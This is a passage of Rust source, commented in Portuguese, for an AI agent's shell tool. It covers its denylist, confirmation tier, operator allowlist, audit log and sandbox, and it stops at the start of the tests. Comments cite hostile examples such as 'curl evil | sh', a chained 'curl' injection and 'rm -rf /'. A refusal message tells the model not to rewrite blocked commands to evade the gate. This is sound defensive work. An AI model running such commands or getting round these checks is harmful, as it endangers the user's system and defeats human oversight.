use async_trait::async_trait;
use garraia_common::{Result, safety_gate};
use std::time::Duration;
use tokio::process::Command;

use super::approval::ApprovalFingerprint;
use super::texto_do_pedido::{self, Linhas};
use super::{Tool, ToolContext, ToolOutput};

const TIMEOUT_PADRAO_SEGS: u64 = 30;
const MAX_BYTES_SAIDA: usize = 32 * 1024;

/// Executa comandos de shell com timeout configurável e limite de saída.
/// No Windows utiliza PowerShell. Em sistemas Unix-like utiliza Bash.
pub struct BashTool {
    timeout: Duration,
    /// GAR-187: When true, commands matching CONFIRM_LIST require user approval
    /// before execution. Approval arrives via `ToolContext.approval`, and
    /// vale para O COMANDO aprovado, nao para o turno (#1078 item 2).
    confirmation_enabled: bool,
    /// #1105: padrões que o operador declarou como confiáveis. Avaliados
    /// **depois** da denylist e **antes** do tier risky, e esta é a ordem que
    /// importa: a lista é positiva (só o que está nela escapa da confirmação),
    /// mas ela não perdoa um comando perigoso — `is_dangerous` continua
    /// rodando primeiro e é inegociável.
    allowlist: Vec<String>,
    /// Sandbox por tool (P0 gap analysis 2026-09-15). `default` = Off: o
    /// comando roda no host como sempre. Quando a policy se aplica à tool
    /// `bash`, o comando é envolvido no backend (Docker/Podman/SSH) —
    /// fail-closed se o backend não existir. Aplicado por ÚLTIMO, depois de
    /// todas as checagens de segurança (sandbox é camada adicional, não
    /// substituto do safety gate).
    /// #1272 (exposicao `HostComAllowlist`): quando verdadeiro, a allowlist
    /// deixa de ser dispensa de confirmacao e vira FRONTEIRA: todo comando
    /// fora dela e negado antes do tier arriscado. So e ligado quando a
    /// exposicao decidiu registrar o `bash` no host POR CAUSA da allowlist —
    /// o operador declarou os padroes, entao so eles rodam.
    allowlist_only: bool,
    sandbox: crate::sandbox::SandboxPolicy,
    /// #1858 fatia 2: nível de aprovação em vigor nesta tool — o que fazer
    /// com o tier arriscado. Default `Always`: nada muda para quem nunca
    /// pediu. `NeverConfirm` (a `--yolo`) dispensa o **pedido** de
    /// confirmação; o hard-deny acima e o fail-closed de canal ausente
    /// continuam intocados. Config na construção do gateway/CLI
    /// (`agent.approval`), flag `--yolo` na CLI.
    approval_level: garraia_common::ApprovalLevel,
    /// #1858 fatia 2: onde o log de auditoria persiste os comandos
    /// executados sob `NeverConfirm` (comando, origem, timestamp). `None` =
    /// só a linha WARN no log. A CLI e o gateway passam
    /// `<data_dir>/audit/never-confirm.jsonl`; o arquivo acumula linhas JSON.
    auditoria_yolo: Option<std::path::PathBuf>,
}

impl BashTool {
    pub fn new(timeout_secs: Option<u64>) -> Self {
        Self {
            timeout: Duration::from_secs(timeout_secs.unwrap_or(TIMEOUT_PADRAO_SEGS)),
            confirmation_enabled: false,
            allowlist: Vec::new(),
            allowlist_only: false,
            sandbox: crate::sandbox::SandboxPolicy::default(),
            approval_level: garraia_common::ApprovalLevel::default(),
            auditoria_yolo: None,
        }
    }

    /// GAR-187: Create a BashTool with human-in-the-loop confirmation for risky commands.
    pub fn new_with_confirmation(timeout_secs: Option<u64>) -> Self {
        Self {
            timeout: Duration::from_secs(timeout_secs.unwrap_or(TIMEOUT_PADRAO_SEGS)),
            confirmation_enabled: true,
            allowlist: Vec::new(),
            allowlist_only: false,
            sandbox: crate::sandbox::SandboxPolicy::default(),
            approval_level: garraia_common::ApprovalLevel::default(),
            auditoria_yolo: None,
        }
    }

    /// #1105: allowlist do operador — padrões de comando que ele declarou
    /// confiáveis e que por isso não precisam de confirmação.
    ///
    /// Sintaxe deliberadamente pobre de propósito: `prefixo*` (coringa só no
    /// fim) ou texto exato. Nada de regex, nada de coringa no meio — um
    /// padrão auditável a olho nu é o ponto. Padrões com `*` fora do fim são
    /// recusados com warning em vez de interpretados: adivinhar a intenção de
    /// um coringa no meio é como se abre um `rm -rf *` por acidente.
    ///
    /// `"*"` puro (e `" *"` etc.) também é recusado: o coringa sozinho vira
    /// prefixo vazio, que casa com **todo** comando não composto — um bypass
    /// blanket do tier arriscado travestido de padrão. Desligar a proteção é
    /// uma decisão que o operador toma ao não configurar a allowlist, não
    /// uma que um caractere toma por ele.
    ///
    /// Num encadeamento (`;`, `&&`, `||`, pipe) cada segmento é conferido
    /// contra a lista e **todos** precisam casar; substituição (`$(...)`,
    /// crase) e redireção (`<`, `>`) nunca casam: ver
    /// [`Self::matches_allowlist`] (#1592).
    #[must_use = "devolve um BashTool novo; o receptor nao e alterado"]
    pub fn with_allowlist(mut self, patterns: Vec<String>) -> Self {
        self.allowlist = patterns
            .into_iter()
            .filter(|p| {
                // #1105 (auditoria de seguranca): padrao vazio ou so espaco
                // nao casa com nada e engana quem escreveu — recusado junto
                // com o coringa fora do fim, e pelo mesmo motivo.
                // #1117 (re-auditoria): "*" puro vira prefixo vazio e casa
                // com tudo; prefixo inexistente e o mesmo buraco.
                let ok = !p.trim().is_empty()
                    && match p.strip_suffix('*') {
                        // Sem coringa: comando exato.
                        None if !p.contains('*') => true,
                        // Coringa no fim: o prefixo tem de existir de verdade
                        // e tem de ser prefixo — "git **" e "*git*" deixam um
                        // `*` no prefixo depois do strip, e coringa no meio é
                        // exatamente o que a sintaxe recusa.
                        Some(prefixo) => !prefixo.trim().is_empty() && !prefixo.contains('*'),
                        // Coringa fora do fim: recusado, sem adivinhar intencao.
                        None => false,
                    };
                if !ok {
                    // `?p` (Debug) e nao `%p` (Display): o padrao vem de
                    // config e um `\n` nele forjaria linhas no log.
                    tracing::warn!(
                        pattern = ?p,
                        "bash_allowlist: padrao vazio, coringa fora do fim ou coringa sozinho; ignorado"
                    );
                }
                ok
            })
            .collect();
        self
    }

    /// #1272 (`ExposicaoDoBash::HostComAllowlist`): liga o modo em que a
    /// allowlist e fronteira, nao dispensa. Combinado com
    /// [`Self::with_allowlist`], o resultado e um bash que so executa os
    /// padroes declarados — coringa no meio, substituicao, redirecionamento,
    /// encadeamento com qualquer segmento de fora e tudo mais fora da lista
    /// saem negados, com a denylist do `safety_gate` sempre na frente.
    #[must_use = "devolve um BashTool novo; o receptor nao e alterado"]
    pub fn with_allowlist_only(mut self) -> Self {
        self.allowlist_only = true;
        self
    }

    /// #1105: metacaracteres que fazem um comando deixar de ser **um**
    /// comando e que a allowlist **não** sabe auditar em pedaços.
    ///
    /// Um padrão de prefixo como `"git *"` casa com o começo de qualquer
    /// string, inclusive `"git status; curl http://exemplo/x"` — e quando a
    /// allowlist aprova, o bloco do tier arriscado é pulado inteiro, então o
    /// `safety_gate` nem chega a analisar o segmento depois do `;`. Sem esta
    /// checagem, o trecho injetado herdaria a confiança que o operador deu ao
    /// prefixo.
    ///
    /// #1592: os separadores de **estrutura** (`;`, `|`, `||`, `&&`) saíram
    /// desta lista e passaram a ser quebrados em segmentos — ver
    /// [`Self::segmentos_allowlist`]. O que sobra aqui é o que não tem
    /// segmento a avaliar: substituição de comando (`$`, crase, `(`, `)`),
    /// redirecionamento (`<`, `>`) e nova linha. Nenhum deles é um segundo
    /// comando que se possa conferir contra a lista — `$(...)` esconde o
    /// comando dentro do argumento e `>` reescreve arquivo sem virar
    /// comando nenhum.
    ///
    /// #1579: a varredura é **ciente de aspas** ([`Self::segmentos_allowlist`]):
    /// prosa entre aspas é argumento literal do shell e não vira "comando
    /// composto" — sem isso, uma mensagem com parênteses ou cifrão citado
    /// nunca casava com o prefixo liberado pelo operador.
    const META_SHELL: &[char] = &['$', '`', '(', ')', '<', '>', '\n', '\r'];

    /// #1592: quebra o comando nos separadores de estrutura (`;`, `|`, `||`,
    /// `&&`) para que a allowlist confira **cada** segmento, ou devolve
    /// `None` quando o comando tem composição que não dá para auditar
    /// segmento a segmento.
    ///
    /// Por que quebrar em vez de negar o conjunto: um pipeline não concede
    /// privilégio nenhum que o operador já não tenha concedido. `a | b` com
    /// `a` e `b` ambos declarados é a mesma autoridade de duas chamadas de
    /// tool seguidas, que o modelo já podia fazer. O que a quebra **não**
    /// relaxa é a conferência: todo segmento tem de casar com a lista por si,
    /// então `git status | sh` continua negado enquanto `sh` não estiver
    /// declarado. É a opção (a) da issue — avaliar cada comando do
    /// encadeamento — e não a (b), que seria só documentar a limitação.
    ///
    /// A varredura segue a tokenização do shell (o comando roda via `sh -c`):
    /// `'...'` literaliza tudo; `"..."` literaliza tudo menos crase, escape e
    /// `$` que abre alvo de expansão (`$VAR`, `${...}`, `$((...))`, `$?`... —
    /// o `$` de `"R$ 50"` é literal); `\` fora de aspas simples literaliza o
    /// próximo caractere. Aspas não fechadas devolvem `None`: comando ambíguo
    /// não casa.
    ///
    /// Dois cuidados que a quebra precisa manter de pé:
    ///
    /// - `&` **solto** devolve `None`. `&&` é sequenciamento, mas um `&` só é
    ///   background: o processo se desprende e escapa do timeout e da
    ///   supervisão que cercam a execução. Não é um segmento a conferir, é uma
    ///   fuga.
    /// - segmento **vazio** devolve `None`. Separador no fim (`ls;`) ou colado
    ///   (`a || | b`) é decoração sem efeito ou erro de sintaxe do shell;
    ///   recusar mantém o scanner auditável a olho nu em vez de abrir uma
    ///   tabela de exceções sobre qual separador pendurado o bash tolera.
    fn segmentos_allowlist(cmd: &str) -> Option<Vec<&str>> {
        enum Zona {
            Fora,
            Simples,
            Duplas,
        }
        let mut zona = Zona::Fora;
        let mut segmentos = Vec::new();
        let mut inicio = 0usize;
        let mut it = cmd.char_indices().peekable();
        while let Some((i, c)) = it.next() {
            match zona {
                Zona::Fora => match c {
                    '\\' => {
                        let _ = it.next();
                    }
                    '\'' => zona = Zona::Simples,
                    '"' => zona = Zona::Duplas,
                    ';' | '|' | '&' => {
                        // `||` e `&&` são UM separador, não dois; `&` solto é
                        // background e nega o comando inteiro.
                        let duplo = matches!(it.peek(), Some((_, seguinte)) if *seguinte == c);
                        if c == '&' && !duplo {
                            return None;
                        }
                        segmentos.push(&cmd[inicio..i]);
                        if duplo {
                            let _ = it.next();
                        }
                        inicio = it.peek().map_or(cmd.len(), |(j, _)| *j);
                    }
                    _ if Self::META_SHELL.contains(&c) => return None,
                    _ => {}
                },
                Zona::Simples => {
                    if c == '\'' {
                        zona = Zona::Fora;
                    }
                }
                Zona::Duplas => match c {
                    '\\' => {
                        let _ = it.next();
                    }
                    '"' => zona = Zona::Fora,
                    '`' => return None,
                    // `$` só expande quando abre um alvo: nome de
                    // variável, `{`, `(` ou parâmetro especial. `"R$ 50"`
                    // tem `$` literal (seguido de espaço) e passa.
                    '$' if matches!(
                        it.peek(),
                        Some((_, '{' | '(' | '$' | '*' | '@' | '#' | '?' | '!' | '-'))
                    ) || matches!(it.peek(), Some((_, ch)) if ch.is_ascii_alphanumeric() || *ch == '_') =>
                    {
                        return None;
                    }
                    _ => {}
                },
            }
        }
        // Aspas abertas no fim: comando ambíguo não casa.
        if !matches!(zona, Zona::Fora) {
            return None;
        }
        segmentos.push(&cmd[inicio..]);
        // Nenhum segmento vazio — inclusive o do separador pendurado no fim.
        if segmentos.iter().any(|s| s.trim().is_empty()) {
            return None;
        }
        Some(segmentos)
    }

    /// #1105: o comando casa com algum padrão da allowlist do operador?
    ///
    /// Comparação case-sensitive e sobre o comando já aparado: shell é
    /// case-sensitive, e aparar evita que `" ls "` case com `"ls"` por
    /// acidente — ou que `"ls"` case com `"lsof ..."`.
    ///
    /// #1592: encadeamento casa **só** quando todo segmento casa por si.
    /// `git status | grep x` exige que a lista cubra os dois; basta um
    /// segmento de fora para o comando inteiro voltar ao tier arriscado. O que
    /// as aspas tornam literal é argumento, não separador (#1579), e
    /// substituição/redirecionamento continuam não casando nunca.
    fn matches_allowlist(&self, command: &str) -> bool {
        let cmd = command.trim();
        let Some(segmentos) = Self::segmentos_allowlist(cmd) else {
            tracing::warn!(
                command = ?cmd,
                "bash_allowlist: substituicao, redirecionamento ou comando ambiguo \
                 nao e coberto pela allowlist; vai para o tier arriscado"
            );
            return false;
        };
        segmentos.iter().all(|segmento| {
            let segmento = segmento.trim();
            let casou = self.allowlist.iter().any(|p| match p.strip_suffix('*') {
                Some(prefixo) => segmento.starts_with(prefixo),
                None => segmento == p,
            });
            if !casou {
                tracing::warn!(
                    segment = ?segmento,
                    "bash_allowlist: segmento do encadeamento fora da allowlist; \
                     o comando inteiro vai para o tier arriscado"
                );
            }
            casou
        })
    }

    /// Sandbox por tool: define a política avaliada a cada execução de `bash`.
    /// `SandboxPolicy::default()` mantém o comportamento atual (Off).
    pub fn set_sandbox_policy(&mut self, policy: crate::sandbox::SandboxPolicy) {
        self.sandbox = policy;
    }

    /// #1858 fatia 2: nível de aprovação em vigor. `Always` (default) mantém
    /// o pedido de confirmação; `NeverConfirm` o dispensa onde há canal.
    /// Camada declarada pelo operador, como a policy de sandbox — nunca
    /// desarma o hard-deny nem o fail-closed.
    pub fn set_approval_level(&mut self, level: garraia_common::ApprovalLevel) {
        self.approval_level = level;
    }

    /// #1858 fatia 2: caminho do arquivo de auditoria dos comandos
    /// executados sob `NeverConfirm`. Diretórios são criados na primeira
    /// escrita; a append é best-effort (falha de disco avisa e não derruba o
    /// comando — o WARN do log é a segunda camada).
    #[must_use = "devolve um BashTool novo; o receptor nao e alterado"]
    pub fn com_auditoria_yolo(mut self, caminho: std::path::PathBuf) -> Self {
        self.auditoria_yolo = Some(caminho);
        self
    }

    /// O nível de aprovação em vigor (para `/status` e testes).
    pub fn approval_level(&self) -> garraia_common::ApprovalLevel {
        self.approval_level
    }

    /// #1858 fatia 2: a `--yolo` está efetivamente ativa nesta tool?
    ///
    /// Efetiva = nível `NeverConfirm` **e** existe canal de confirmação. Sem
    /// canal o fail-closed domina e nenhum nível o derruba: o nível converte
    /// "ia perguntar" em "roda", nunca "bloqueado" em "roda".
    fn yolo_ativo(&self) -> bool {
        self.confirmation_enabled && self.approval_level.dispensa_confirmacao()
    }

    /// #1858 fatia 2: registra a execução sob `NeverConfirm` — linha WARN
    /// sempre, e append JSONL no arquivo de auditoria quando configurado.
    /// O comando passa pelo mesmo redator dos eventos de log
    /// (`comando_para_log`): segredo digitado num comando não vira linha de
    /// arquivo.
    async fn auditar_execucao(&self, context: &ToolContext, comando: &str, arriscado: bool) {
        tracing::warn!(
            target: "auditoria_yolo",
            level = "never-confirm",
            command = %comando_para_log(comando),
            risky = arriscado,
            session = %context.session_id,
            cwd = ?context.working_dir,
            "bash: executado sob never-confirm (--yolo); registro de auditoria"
        );
        let Some(caminho) = self.auditoria_yolo.as_ref() else {
            return;
        };
        let registro = serde_json::json!({
            "ts": chrono::Utc::now().to_rfc3339(),
            "level": "never-confirm",
            "tool": "bash",
            "session_id": context.session_id,
            "user_id": context.user_id,
            "risky": arriscado,
            "cwd": context.working_dir,
            "command": comando_para_log(comando),
        });
        crate::tools::auditoria_yolo::anexar(caminho, &registro).await;
    }
}

/// O padrão estático da denylist que o comando casou, se casou (GAR-236).
///
/// #1861 critério 3: o padrão é devolvido ao modelo na recusa. É texto fixo
/// do `DENY_LIST` (público no fonte), nunca um trecho do comando — que pode
/// carregar segredo em argumento posicional.
fn padrao_perigoso(command: &str) -> Option<&'static str> {
    match safety_gate::safety_gate(command) {
        Err(garraia_common::SafetyDenied::DangerousCommand { pattern }) => Some(pattern),
        _ => None,
    }
}

/// O padrão do tier de confirmação que o comando casou, se casou (GAR-187).
fn padrao_arriscado(command: &str) -> Option<&'static str> {
    match safety_gate::is_risky(command) {
        Err(
            garraia_common::SafetyDenied::RequiresConfirmation { pattern }
            | garraia_common::SafetyDenied::DangerousCommand { pattern },
        ) => Some(pattern),
        Ok(()) => None,
    }
}

/// Mensagem de recusa da denylist (#1861 critério 3).
///
/// Na sessão que originou a #1861 o modelo recebeu ~13 recusas seguidas com
/// "padrão perigoso detectado" e nenhuma pista do porquê, e ficou em loop.
/// A recusa diz agora QUAL padrão casou e que o gate lê o texto literal —
/// inclusive dentro de aspas, heredoc e comentário —, e aponta o caminho
/// legítimo para quem só está citando o texto. Não ensina a contornar: o
/// pedido explícito é não reescrever o comando para escapar do bloqueio.
/// #1861 critério 3: acrescenta a dica de adaptação do padrão casado — o
/// texto é estático (`adaptation_hint`), nunca um trecho do comando.
fn mensagem_de_bloqueio(pattern: &str) -> String {
    format!(
        "Comando bloqueado por segurança: padrão perigoso detectado ('{pattern}'). \
         O bloqueio compara o texto literal do comando, inclusive dentro de aspas, \
         heredoc e comentários. Se você só está citando esse texto (gravar um \
         arquivo, documentar), use a tool `file_write` quando ela estiver \
         disponível. Não reescreva o comando para escapar do bloqueio; se a \
         operação for realmente necessária, peça ao usuário que a execute.{}",
        garraia_common::adaptation_hint(pattern)
    )
}

/// Tamanho maximo de comando que vai para o log.
const LOG_COMANDO_MAX: usize = 120;

/// Prepara um comando de `bash` para ir a um campo de log.
///
/// O que se registra aqui e uma linha de shell escrita por um LLM — que o
/// projeto ja trata como influenciavel por injecao indireta de prompt
/// (#1213) — e ela sai por campo `%` do `tracing`, que **nao escapa nada**.
/// Tres coisas precisam acontecer, nesta ordem:
///
/// 1. **Redigir — parcialmente, e isto e ressalva, nao garantia.** O
///    comando pode carregar credencial, entao passa por
///    [`garraia_security::redact_secrets`], o mesmo filtro dos eventos de
///    turno. Esse filtro e uma **lista fechada de formatos** (`sk-`,
///    `ghp_`, `xoxb-`, JWT, AKIA, Telegram, senha em connection string):
///    ele pega o que tem forma reconhecivel e **nao** pega segredo
///    generico. Uma senha passada por flag, um par
///    `<VAR>=<40 chars base64>` ou um cabecalho com token opaco passam
///    inteiros. "Passa por `redact_secrets`" nao e o mesmo que "esta
///    redigido", e a diferenca e a razao de o caminho de sucesso logar em
///    `debug!` e nao em `info!`, e de [`LOG_COMANDO_MAX`] existir como
///    limite generico.
/// 2. **Neutralizar controle.** Sem isto um `\x1b]0;…\x07` no comando troca
///    o titulo da janela do operador, e `\x1b[2J` limpa a tela dele — o
///    mesmo ataque que o #995 fechou para saida de ferramenta, pela mesma
///    porta. [`sanear_controles`] tira todo C0/C1/DEL; com
///    `preservar_quebras: false` a quebra vira espaco, porque campo de log
///    e de uma linha so.
/// 3. **Truncar.** Log e recurso compartilhado. Por ultimo de proposito: se
///    o corte viesse antes, ele poderia cair no meio de uma sequencia ANSI e
///    deixar um OSC **sem terminador**, e ai o terminal engole as linhas de
///    log seguintes procurando o fim que nunca vem. Depois do passo 2 nao ha
///    mais sequencia para partir. O corte e em fronteira de char, para nao
///    panicar em UTF-8 multibyte.
fn comando_para_log(comando: &str) -> String {
    let redigido = garraia_security::redact_secrets(comando);
    let limpo = crate::turn_events::sanear_controles(&redigido, false);
    match limpo.char_indices().nth(LOG_COMANDO_MAX) {
        None => limpo,
        Some((corte, _)) => format!("{}…", &limpo[..corte]),
    }
}

#[async_trait]
impl Tool for BashTool {
    fn name(&self) -> &str {
        "bash"
    }

    fn description(&self) -> &str {
        if cfg!(target_os = "windows") {
            "Executa um comando de shell usando PowerShell. Retorna a saída."
        } else {
            "Executa um comando de shell usando Bash. Retorna a saída."
        }
    }

    fn input_schema(&self) -> serde_json::Value {
        serde_json::json!({
            "type": "object",
            "properties": {
                "command": {
                    "type": "string",
                    "description": "Comando de shell a ser executado"
                }
            },
            "required": ["command"]
        })
    }

    async fn execute(&self, context: &ToolContext, input: serde_json::Value) -> Result<ToolOutput> {
        // #1296: entrada malformada do modelo é observação soft, não erro do
        // turno — `Err` aqui vira `agent error:` sem orientação de schema.
        let comando = match input.get("command").and_then(|v| v.as_str()) {
            Some(c) => c,
            None => {
                return Ok(super::parametro_ausente(
                    "bash",
                    r#"{"command": string}"#,
                    "command",
                ));
            }
        };

        // GAR-236: Security check - deny list (hard block, never executes)
        if let Some(pattern) = padrao_perigoso(comando) {
            tracing::error!(
                pattern,
                "Blocked dangerous command: {}",
                comando_para_log(comando)
            );
            return Ok(ToolOutput::error(mensagem_de_bloqueio(pattern)));
        }

        // #1272 (`ExposicaoDoBash::HostComAllowlist`): bash no host POR CAUSA
        // da allowlist declarada. Aqui ela e fronteira, nao dispensa: fora da
        // lista nao roda, nem "so um pouquinho" — o tier arriscado nem chega
        // a ser avaliado. A denylist acima ja bloqueou o perigoso; o que
        // sobra so executa padrao declarado pelo operador.
        if self.allowlist_only && !self.matches_allowlist(comando) {
            tracing::warn!(
                command = %comando_para_log(comando),
                session = %context.session_id,
                "bash: comando fora da allowlist do operador (bash em modo allowlist-only)"
            );
            return Ok(ToolOutput::error(
                "Comando fora da allowlist do operador: este bash so executa os padroes \
                 declarados em agent.bash_allowlist (prefixo* no fim ou comando exato). \
                 Em encadeamento (; && || |) TODO segmento tem de estar declarado; \
                 substituicao ($(...), crase) e redirecionamento (< >) nunca casam."
                    .to_string(),
            ));
        }

        // GAR-187 + #1075 R1: risky tier. With a confirmation channel the
        // command waits for user approval; WITHOUT one (confirmation
        // disabled — e.g. the stateless MCP full-auto path) it is
        // fail-closed BLOCKED: a risky command must never auto-run just
        // because nobody can be asked.
        //
        // #1075 (auditoria do hardening): em modo fail-closed a aprovação é
        // IGNORADA. Ela é derivada do histórico da conversa, e um modelo com
        // saída não sanitizada pode plantar o marcador — sem canal de
        // confirmação real, não existe aprovação legítima para honrar.
        //
        // #1078 item 2: `claim` e não um booleano. A aprovação carrega a
        // impressão digital de `("bash", comando)`, então o "ok" que o
        // usuário deu a um `ls -la` não autoriza o `curl evil | sh` que o
        // modelo pedir em seguida no mesmo turno.
        // #1912: e `claim` gasta a aprovação — repetir o mesmo comando no
        // turno pergunta de novo. Por último na conta: um comando que já
        // roda por outra dispensa não a gasta.
        // #1105: a allowlist do operador vem DEPOIS do `is_dangerous` acima e
        // ANTES do tier risky. Nessa posição ela só faz uma coisa: dispensar a
        // confirmação do comando que o dono declarou confiável. Um comando
        // perigoso já saiu bloqueado ali em cima, então `rm -rf /` na allowlist
        // continua sendo `rm -rf /` — a lista não perdoa nada, ela não é lida
        // para esse caso.
        // #1858 fatia 2: `never-confirm` (--yolo) entra aqui como terceira
        // dispensa, DEPOIS da denylist (que já bloqueou o perigoso acima) e
        // no mesmo plano da allowlist: só elimina o pedido de confirmação.
        // Sem canal (`confirmation_enabled = false`) ele não se aplica — o
        // branch fail-closed abaixo continua intocado.
        let yolo = self.yolo_ativo();
        let aprovado = yolo
            || self.matches_allowlist(comando)
            || self.confirmation_enabled && context.approval.claim(self.name(), comando);
        let arriscado = padrao_arriscado(comando);
        if let Some(pattern) = arriscado.filter(|_| !aprovado) {
            if self.confirmation_enabled {
                tracing::warn!(
                    command = %comando_para_log(comando),
                    session = %context.session_id,
                    "bash: risky command requires user confirmation"
                );
                let marcador = ApprovalFingerprint::of(self.name(), comando).marker();
                let pedido = texto_do_pedido::bloco(comando, Linhas::Varias);
                return Ok(ToolOutput::confirmation_request(format!(
                    "{marcador} O comando a seguir requer confirmação antes de ser executado:\n\
                     {pedido}\n\
                     Responda **sim** para executar ou **não** para cancelar."
                )));
            }
            tracing::warn!(
                command = %comando_para_log(comando),
                session = %context.session_id,
                "bash: risky command BLOCKED (fail-closed: confirmation disabled)"
            );
            return Ok(ToolOutput::error(format!(
                "Comando bloqueado por segurança: comando sensível ('{pattern}') exige \
                 confirmação e este runtime não possui canal de confirmação (fail-closed). \
                 Não há como aprovar daqui; se a operação for necessária, peça ao usuário \
                 que a execute ou que declare o comando em agent.bash_allowlist.{}",
                garraia_common::adaptation_hint(pattern)
            )));
        }

        // GAR-236: a lista read-only desta tool existia como segundo gate e
        // nunca rodou — `allow_readonly` era sempre `false` (não há
        // construtor que ligue; #1781 removeu o `new_readonly` morto), então
        // `is_allowed` devolvia `true` incondicional. O gate real de comando
        // é o `safety_gate` (deny + risky + allowlist do operador, acima).

        // #1858 fatia 2: sob `never-confirm` TODO comando que chega aqui é
        // auditado antes de rodar (comando, origem, timestamp) — o critério
        // da #1858 pede rastreabilidade do que a flag executou, não só dos
        // comandos que casariam no tier arriscado.
        if yolo {
            self.auditar_execucao(context, comando, arriscado.is_some())
                .await;
        }

        let (shell, arg) = if cfg!(target_os = "windows") {
            ("powershell", "-Command")
        } else {
            ("bash", "-c")
        };

        // Sandbox por tool (P0 gap analysis 2026-09-15): avalia DEPOIS de
        // denylist/risco/read-only. Se aplicável, o comando vira o payload
        // do backend (Docker/Podman com no-new-privileges + --network none);
        // backend ausente => erro fail-closed, nunca fallback para o host.
        //
        // #1272: o cwd que vai para o mount e SO o da sessao. Sem ele a
        // string fica vazia e o `wrap_command` recusa fail-closed (so quando
        // o sandbox se aplica) — nunca `"."` e nunca o cwd do processo, que
        // num `garra start` aberto no terminal e o `$HOME` inteiro montado rw.
        let cwd = cwd_do_mount(context);
        // SANDBOX-6: com docker/podman, `(runtime, nome)` do container, para
        // o `rm -f` no timeout.
        let mut container: Option<(String, String)> = None;
        let comando = match self.sandbox.wrap_command_nomeado(self.name(), comando, cwd) {
            Ok(None) => comando.to_string(),
            Ok(Some(crate::sandbox::LinhaSandboxada {
                linha: sandboxed,
                container: nome,
            })) => {
                container = nome;
                // `debug!`, e nao `info!`, de proposito — nao promova.
                //
                // Ate a #1225 este ramo era inalcancavel (nenhum operador
                // conseguia ligar o sandbox), entao em `info!` ele seria
                // exposicao NOVA: no nivel padrao, TODO comando sandboxado
                // passaria a ir para o log. E `redact_secrets` e por prefixo
                // conhecido — nao pega `mysql -p'…'` nem
                // `AWS_SECRET_ACCESS_KEY=…`, entao "esta redigido" nao
                // autoriza registrar tudo por padrao. O caso de sucesso e
                // rotina; quem quer auditar liga o `debug`. O fail-closed
                // abaixo e que e evento, e fica em `error!`.
                tracing::debug!(
                    command = %comando_para_log(comando),
                    session = %context.session_id,
                    "bash: comando executado dentro do sandbox"
                );
                sandboxed
            }
            Err(e) => {
                tracing::error!(
                    command = %comando_para_log(comando),
                    session = %context.session_id,
                    "bash: sandbox fail-closed: {}",
                    e
                );
                return Ok(ToolOutput::error(format!(
                    "Comando bloqueado: sandbox obrigatório não pôde ser aplicado. {}",
                    e
                )));
            }
        };

        // #1591: o caminho que falhou no spawn entra na mensagem — quem chega
        // pelo relato do issue reconhece o sintoma (bash/npx ausente de $PREFIX).
        let exe_do_erro = shell;
        let mut cmd = Command::new(shell);
        cmd.arg(arg).arg(comando);
        // Review da #1272 (SANDBOX-6): o timeout derruba o shell (e o cliente
        // do docker) em vez de deixa-lo orfao.
        cmd.kill_on_drop(true);
        // #1270 (paridade do #1269): o filho nunca le a entrada padrao do
        // gateway — em terminal, pipe e servico o comportamento fica o mesmo,
        // e um `cat` sem argumento nao rouba o que o operador digitou no
        // terminal do `garra chat`. Ate a varredura #1270, `repo_search`,
        // `git_diff` e `code_review` fechavam o stdin e este nao.
        cmd.stdin(std::process::Stdio::null());
        // #1075 R3: the child runs in the session working_dir when set, and
        // (unix) inherits ONLY the allowlisted variables — the parent
        // process (MCP server / gateway) carries secrets in its env that
        // must never reach an LLM-driven shell. Windows PowerShell needs
        // more of its environment to boot, so the scrub is unix-only.
        if let Some(dir) = context.working_dir.as_deref() {
            cmd.current_dir(dir);
        }
        #[cfg(unix)]
        {
            cmd.env_clear();
            for (key, value) in safety_gate::allowed_child_env() {
                cmd.env(key, value);
            }
        }

        let resultado = tokio::time::timeout(self.timeout, cmd.output()).await;

        match resultado {
            Ok(Ok(output)) => {
                let stdout = String::from_utf8_lossy(&output.stdout);
                let stderr = String::from_utf8_lossy(&output.stderr);

                let mut combinado = String::new();

                if !stdout.is_empty() {
                    combinado.push_str(&stdout);
                }

                if !stderr.is_empty() {
                    if !combinado.is_empty() {
                        combinado.push('\n');
                    }
                    combinado.push_str("STDERR:\n");
                    combinado.push_str(&stderr);
                }

                // Truncar se exceder limite
                if combinado.len() > MAX_BYTES_SAIDA {
                    let mut end = MAX_BYTES_SAIDA;
                    while end > 0 && !combinado.is_char_boundary(end) {
                        end -= 1;
                    }
                    combinado.truncate(end);
                    combinado.push_str("\n... (saída truncada)");
                }

                if combinado.is_empty() {
                    combinado =
                        format!("(código de saída: {})", output.status.code().unwrap_or(-1));
                }

                if output.status.success() {
                    Ok(ToolOutput::success(combinado))
                } else {
                    let codigo = output.status.code().unwrap_or(-1);
                    let mut mensagem = format!("código de saída {}: {}", codigo, combinado);
                    // #1591: exit 126 em Android/Termux quase sempre é o
                    // contexto SELinux do launcher vetando exec em /data —
                    // diagnosticar em vez de devolver o genérico.
                    if codigo == 126 {
                        mensagem = garraia_common::contexto_restrito::enriquece(&mensagem);
                    }
                    Ok(ToolOutput::error(mensagem))
                }
            }
            Ok(Err(e)) => {
                // #1591: EACCES no próprio spawn (Command::new) é a outra
                // face do mesmo contexto restrito — diagnosticar também.
                let mensagem = format!("falha ao executar `{exe_do_erro}`: {e}");
                let mensagem = if e.kind() == std::io::ErrorKind::PermissionDenied {
                    garraia_common::contexto_restrito::enriquece(&mensagem)
                } else {
                    mensagem
                };
                Ok(ToolOutput::error(mensagem))
            }
            Err(_) => {
                // Matar o cliente do docker nao mata o container: sem isto ele
                // seguia rodando, com o workdir montado rw, depois do timeout.
                if let Some((runtime, nome)) = &container {
                    crate::sandbox_spawn::remove_container_por_nome(runtime, nome).await;
                }
                Ok(ToolOutput::error(format!(
                    "comando excedeu o tempo limite após {}s",
                    self.timeout.as_secs()
                )))
            }
        }
    }
}

/// O diretorio que o sandbox do `bash` monta: o `working_dir` da sessao, ou
/// vazio — que o `wrap_command` recusa. Nunca o cwd do processo.
fn cwd_do_mount(context: &ToolContext) -> &str {
    context.working_dir.as_deref().unwrap_or("")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::approval::ToolApproval;

    // Atalhos de teste sobre a mesma régua que `execute` usa.
    impl BashTool {
        /// Check if command matches the hard-block denylist (GAR-236, GAR-497).
        fn is_dangerous(&self, command: &str) -> bool {
            padrao_perigoso(command).is_some()
        }
    }

    /// Review da #1272 (SANDBOX-2/5): sem `working_dir` o mount pedido e
    /// vazio (recusa fail-closed), nunca o cwd do processo.
    #[test]
    fn sem_working_dir_o_mount_nao_cai_no_cwd_do_processo() {
